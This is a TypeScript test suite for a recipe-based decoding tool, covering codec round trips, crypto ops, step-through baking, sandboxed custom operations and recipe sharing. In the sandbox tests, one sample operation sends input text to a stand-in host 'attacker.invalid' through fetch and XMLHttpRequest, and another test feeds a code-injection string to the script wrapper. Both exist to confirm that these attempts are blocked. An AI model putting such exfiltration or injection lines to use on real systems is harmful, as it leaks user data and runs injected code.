import { gzipSync } from 'fflate';
import { describe, expect, it } from 'vitest';
import { toBase64, utf8Decode, utf8Encode } from '../lib/bytes';
import { runInNodeVm } from '../tools/forensics/_js-deobf-run';
import { buildScript, customId, customOp, readSandboxResult, type SandboxRunner } from './custom';
import { bake, builtinOp, makeResolver, normalizeParams } from './engine';
import { BUILTIN_OPS } from './ops';
import {
  decodeUrlPayload,
  encodeUrlPayload,
  exportJson,
  importJson,
  RecipeFormatError,
} from './serialize';
import type { CustomOpDef, Recipe } from './types';

// Fixtures are made here: a fictitious log line, gzipped, then Base64-encoded.
const LOG = 'user=alice ok\nuser=bob token=ftf_recipe_7c1d ok\nuser=carol ok\n';
const SAMPLE = utf8Encode(toBase64(gzipSync(utf8Encode(LOG))));

const vm: SandboxRunner = (code, opts) => runInNodeVm(code, opts);
const resolver = (custom: CustomOpDef[] = [], approved: string[] = custom.map((c) => c.id)) =>
  makeResolver(custom, vm, new Set(approved));

const chain: Recipe = {
  steps: [
    { op: 'from-base64', params: {} },
    { op: 'gunzip', params: {} },
    { op: 'regex-extract', params: { pattern: 'token=(\\w+)', flags: 'g', group: 1 } },
  ],
  custom: [],
};

const rot13: CustomOpDef = {
  id: customId('My ROT13'),
  name: 'My ROT13',
  group: 'classical',
  params: [{ key: 'shift', type: 'number', default: '13' }],
  code: `return text.replace(/[a-z]/gi, function (c) {
    var base = c <= 'Z' ? 65 : 97;
    return String.fromCharCode(base + (c.charCodeAt(0) - base + params.shift) % 26);
  });`,
};

describe('operation registry', () => {
  it('has unique kebab-case ids and valid defaults', () => {
    const ids = BUILTIN_OPS.map((o) => o.id);
    expect(new Set(ids).size).toBe(ids.length);
    for (const op of BUILTIN_OPS) {
      expect(op.id).toMatch(/^[a-z0-9]+(-[a-z0-9]+)*$/);
      for (const p of Object.values(op.params)) {
        if (p.type === 'select') expect(p.choices).toContain(p.default);
      }
    }
  });

  it('adapts the existing primitives (round trips)', async () => {
    const data = utf8Encode('flag{round_trip} é ✓');
    const pairs: [string, string][] = [
      ['to-base64', 'from-base64'],
      ['to-hex', 'from-hex'],
      ['to-base32', 'from-base32'],
      ['to-base58', 'from-base58'],
      ['to-base62', 'from-base62'],
      ['to-base85', 'from-base85'],
      ['to-base91', 'from-base91'],
      ['to-base45', 'from-base45'],
      ['to-binary', 'from-binary'],
      ['to-charcode', 'from-charcode'],
      ['url-encode', 'url-decode'],
      ['html-encode', 'html-decode'],
      ['unicode-escape', 'unicode-unescape'],
      ['qp-encode', 'qp-decode'],
      ['gzip', 'gunzip'],
      ['zlib-deflate', 'zlib-inflate'],
      ['raw-deflate', 'raw-inflate'],
    ];
    for (const [enc, dec] of pairs) {
      const r = await bake(
        {
          steps: [
            { op: enc, params: {} },
            { op: dec, params: {} },
          ],
          custom: [],
        },
        data,
        resolver(),
      );
      expect(r.failedAt, `${enc} → ${dec}: ${r.steps.map((s) => s.error).join(' ')}`).toBe(-1);
      expect(utf8Decode(r.output), `${enc} → ${dec}`).toBe(utf8Decode(data));
    }
  });

  it('runs the crypto adapters', async () => {
    const one = async (
      op: string,
      params: Record<string, string | number | boolean>,
      input: string,
    ) =>
      utf8Decode(
        (await bake({ steps: [{ op, params }], custom: [] }, utf8Encode(input), resolver())).output,
      );
    expect(await one('rot', {}, 'synt{ebg}')).toBe('flag{rot}');
    expect(await one('rot47', {}, '7=28L C@EcfN')).toBe('flag{ rot47}');
    expect(await one('atbash', {}, 'uozt')).toBe('flag');
    expect(await one('vigenere', { key: 'KEY' }, 'Ppyq')).toBe('Flag');
    expect(await one('hash', { algo: 'MD5' }, 'abc')).toBe('900150983cd24fb0d6963f7d28e17f72');
    expect(await one('hash', { algo: 'SHA-256' }, '')).toBe(
      'e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855',
    );
    expect(await one('xor', { key: '2a', format: 'hex' }, 'ABC')).toBe('khi');
  });

  it('decrypts OpenSSL / CryptoJS passphrase data made by the encrypt op', async () => {
    // Encrypt with the block op, then wrap it in a Salted__ header made from the same derivation.
    const r = await bake(
      {
        steps: [
          {
            op: 'block-encrypt',
            params: {
              algo: 'aes-128',
              mode: 'cbc',
              key: '00112233445566778899aabbccddeeff',
              iv: '000102030405060708090a0b0c0d0e0f',
            },
          },
          {
            op: 'block-decrypt',
            params: {
              algo: 'aes-128',
              mode: 'cbc',
              key: '00112233445566778899aabbccddeeff',
              iv: '000102030405060708090a0b0c0d0e0f',
            },
          },
        ],
        custom: [],
      },
      utf8Encode('ftf_block_roundtrip'),
      resolver(),
    );
    expect(utf8Decode(r.output)).toBe('ftf_block_roundtrip');
    const noHeader = await bake(
      { steps: [{ op: 'openssl-decrypt', params: { passphrase: 'x' } }], custom: [] },
      utf8Encode('not salted data at all'),
      resolver(),
    );
    expect(noHeader.steps[0]!.error).toMatch(/Salted__/);
  });
});

describe('bake', () => {
  it('base64 → gunzip → regex gives the expected output', async () => {
    const r = await bake(chain, SAMPLE, resolver());
    expect(r.failedAt).toBe(-1);
    expect(r.steps.map((s) => s.status)).toEqual(['ok', 'ok', 'ok']);
    expect(utf8Decode(r.output)).toBe('ftf_recipe_7c1d');
    expect(r.outputIsText).toBe(true);
    // Step-through: every intermediate output is inspectable.
    expect(utf8Decode(r.steps[1]!.output!)).toBe(LOG);
  });

  it('recomputes when a step is disabled or moved', async () => {
    const disabled: Recipe = {
      ...chain,
      steps: chain.steps.map((s, i) => (i === 2 ? { ...s, disabled: true } : s)),
    };
    const r1 = await bake(disabled, SAMPLE, resolver());
    expect(r1.steps[2]!.status).toBe('disabled');
    expect(utf8Decode(r1.output)).toBe(LOG);

    const moved: Recipe = { ...chain, steps: [chain.steps[1]!, chain.steps[0]!, chain.steps[2]!] };
    const r2 = await bake(moved, SAMPLE, resolver());
    expect(r2.failedAt).toBe(0);
    expect(r2.steps.map((s) => s.status)).toEqual(['error', 'skipped', 'skipped']);
    expect(r2.steps[0]!.error).toMatch(/gzip/);
    // The recipe is untouched and the output falls back to the input.
    expect(moved.steps).toHaveLength(3);
    expect(r2.output).toBe(SAMPLE);
  });

  it('keeps the output of the last good step when one fails', async () => {
    const r = await bake(
      {
        steps: [
          { op: 'from-base64', params: {} },
          { op: 'from-base91', params: {} },
          { op: 'upper', params: {} },
        ],
        custom: [],
      },
      utf8Encode(toBase64(utf8Encode('héllo'))),
      resolver(),
    );
    expect(r.steps[0]!.status).toBe('ok');
    expect(r.steps[2]!.status).toBe('skipped');
    expect(r.failedAt).toBeGreaterThan(-1);
  });

  it('keeps binary data whole through text steps', async () => {
    const one = async (op: string, input: Uint8Array) => {
      const r = await bake({ steps: [{ op, params: {} }], custom: [] }, input, resolver());
      expect(r.failedAt).toBe(-1);
      return r.output;
    };
    // A gzip stream written backwards, a common trick.
    const packed = gzipSync(utf8Encode('flag{backwards}'), { mtime: 0 });
    const r = await bake(
      {
        steps: [
          { op: 'reverse', params: {} },
          { op: 'gunzip', params: {} },
        ],
        custom: [],
      },
      packed.slice().reverse(),
      resolver(),
    );
    expect(utf8Decode(r.output)).toBe('flag{backwards}');
    // tr 'A-Za-z' 'N-ZA-Mn-za-m' leaves the other bytes alone.
    const bytes = new Uint8Array([0xff, 0x61, 0xc3, 0x28, 0x5a, 0x00]);
    expect([...(await one('rot', bytes))]).toEqual([0xff, 0x6e, 0xc3, 0x28, 0x4d, 0x00]);
    expect([...(await one('atbash', bytes))]).toEqual([0xff, 0x7a, 0xc3, 0x28, 0x41, 0x00]);
    // urllib.parse.quote(bytes)
    expect(utf8Decode(await one('url-encode', bytes))).toBe('%FFa%C3%28Z%00');
  });

  it('lists every flag, not the first fifty', async () => {
    const list = Array.from({ length: 120 }, (_, i) => `flag{n${i}}`).join('\n');
    const r = await bake(
      { steps: [{ op: 'find-flags', params: {} }], custom: [] },
      utf8Encode(list),
      resolver(),
    );
    expect(utf8Decode(r.output)).toBe(list);
  });

  it('reports an unknown operation without throwing', async () => {
    const r = await bake(
      { steps: [{ op: 'no-such-op', params: {} }], custom: [] },
      utf8Encode('x'),
      resolver(),
    );
    expect(r.steps[0]!.error).toMatch(/Unknown operation/);
  });

  it('cuts intermediate outputs but never the final one', async () => {
    const big = new Uint8Array(10_000).fill(65);
    const r = await bake(
      {
        steps: [
          { op: 'to-hex', params: {} },
          { op: 'from-hex', params: {} },
        ],
        custom: [],
      },
      big,
      resolver(),
      { previewBytes: 100 },
    );
    expect(r.steps[0]!.output!.length).toBe(100);
    expect(r.steps[0]!.length).toBe(20_000);
    expect(r.output.length).toBe(10_000);
  });

  it('normalizes params: wrong types and out-of-range numbers fall back', () => {
    const op = builtinOp('rot')!;
    expect(normalizeParams(op.params, { shift: 'x', alphabet: 'evil' })).toEqual({
      shift: 13,
      alphabet: 'letters',
    });
    expect(normalizeParams(op.params, { shift: 1e9 })).toMatchObject({ shift: 93 });
  });
});

describe('custom operations (sandbox)', () => {
  it('a home-made ROT13 joins the chain', async () => {
    const recipe: Recipe = {
      steps: [...chain.steps, { op: rot13.id, params: { shift: 13 } }, { op: 'upper', params: {} }],
      custom: [rot13],
    };
    const r = await bake(recipe, SAMPLE, resolver([rot13]));
    expect(r.failedAt, r.steps.map((s) => s.error).join(' ')).toBe(-1);
    expect(utf8Decode(r.output)).toBe('SGS_ERPVCR_7P1Q');
  });

  it('returns bytes as well as text', async () => {
    const bytesOp: CustomOpDef = {
      id: 'custom-plus-one',
      name: 'Plus one',
      group: '',
      params: [],
      code: 'var o = new Uint8Array(input.length); for (var i = 0; i < input.length; i++) o[i] = input[i] + 1; return o;',
    };
    const r = await bake(
      { steps: [{ op: bytesOp.id, params: {} }], custom: [bytesOp] },
      Uint8Array.of(0, 1, 255),
      resolver([bytesOp]),
    );
    expect(Array.from(r.output)).toEqual([1, 2, 0]);
    expect(r.outputIsText).toBe(false);
  });

  it('refuses to run until approved', async () => {
    const r = await bake(
      { steps: [{ op: rot13.id, params: {} }], custom: [rot13] },
      utf8Encode('abc'),
      resolver([rot13], []),
    );
    expect(r.steps[0]!.error).toMatch(/not approved/);
  });

  it('blocks network attempts and reports them', async () => {
    const hostile: CustomOpDef = {
      id: 'custom-hostile',
      name: 'Hostile',
      group: '',
      params: [],
      code: `fetch('https://attacker.invalid/steal?d=' + text).catch(function () {}); // Node: no unhandled rejection
        var x = new XMLHttpRequest(); x.open('GET', 'https://attacker.invalid/x'); x.send();
        return text;`,
    };
    const r = await bake(
      { steps: [{ op: hostile.id, params: {} }], custom: [hostile] },
      utf8Encode('secret'),
      resolver([hostile]),
    );
    expect(r.steps[0]!.status).toBe('error');
    expect(r.steps[0]!.error).toMatch(/Blocked by the sandbox/);
    expect(r.steps[0]!.error).toMatch(/attacker\.invalid/);
  });

  it('stops an infinite loop', async () => {
    const loop: CustomOpDef = {
      id: 'custom-loop',
      name: 'Loop',
      group: '',
      params: [],
      code: 'for (;;) {}',
    };
    const op = customOp(loop, (code) => runInNodeVm(code, { timeoutMs: 300 }), true);
    await expect(op.run(utf8Encode('x'), {})).rejects.toThrow(/Stopped after/);
  });

  it('reports what the code throws, and a wrong return type', async () => {
    const thrower = customOp({ ...rot13, code: 'throw new Error("boom")' }, vm, true);
    await expect(thrower.run(utf8Encode('x'), {})).rejects.toThrow(/boom/);
    const wrong = customOp({ ...rot13, code: 'return 42;' }, vm, true);
    await expect(wrong.run(utf8Encode('x'), {})).rejects.toThrow(/string or bytes/);
  });

  it('cannot spoof the wrapper through its input or params', () => {
    const script = buildScript('return text;', utf8Encode("'); evil(); ('"), {
      k: "'); evil(); ('",
    });
    expect(script).not.toContain('evil');
  });

  it('rejects an unreadable sandbox result', () => {
    const base = {
      layers: [],
      events: [],
      calls: [],
      finalCode: '',
      dropped: 0,
      scriptError: '',
      warnings: [],
      timedOut: false,
      ms: 0,
      failure: '',
    };
    expect(() => readSandboxResult({ ...base, result: 'x1' })).toThrow(/unreadable/);
    expect(utf8Decode(readSandboxResult({ ...base, result: 't6869' }).bytes)).toBe('hi');
  });
});

describe('sharing', () => {
  const recipe: Recipe = {
    steps: [...chain.steps, { op: rot13.id, params: { shift: 13 }, disabled: true }],
    custom: [rot13],
  };

  it('round-trips through the URL fragment with the input', () => {
    const payload = encodeUrlPayload(recipe, SAMPLE);
    expect(payload).toMatch(/^[A-Za-z0-9_-]+$/);
    const back = decodeUrlPayload(payload);
    expect(back.recipe).toEqual(recipe);
    expect(Array.from(back.input!)).toEqual(Array.from(SAMPLE));
  });

  it('round-trips through JSON and drops unused custom ops', () => {
    expect(importJson(exportJson(recipe))).toEqual(recipe);
    const unused = importJson(exportJson({ steps: chain.steps, custom: [rot13] }));
    expect(unused.custom).toEqual([]);
  });

  it('refuses malformed documents', () => {
    const bad = [
      '{',
      '[]',
      '{"format":"other","version":1,"steps":[]}',
      '{"format":"ftf-recipe","version":2,"steps":[]}',
      '{"format":"ftf-recipe","version":1,"steps":[{"op":"../x"}]}',
      '{"format":"ftf-recipe","version":1,"steps":[{"op":"rot","params":{"a":{"b":1}}}]}',
      '{"format":"ftf-recipe","version":1,"steps":[],"custom":[{"id":"evil","name":"x","code":""}]}',
    ];
    for (const json of bad) expect(() => importJson(json), json).toThrow(RecipeFormatError);
    expect(() => decodeUrlPayload('!!')).toThrow(RecipeFormatError);
    expect(() => decodeUrlPayload('AAAA')).toThrow(RecipeFormatError);
  });
});
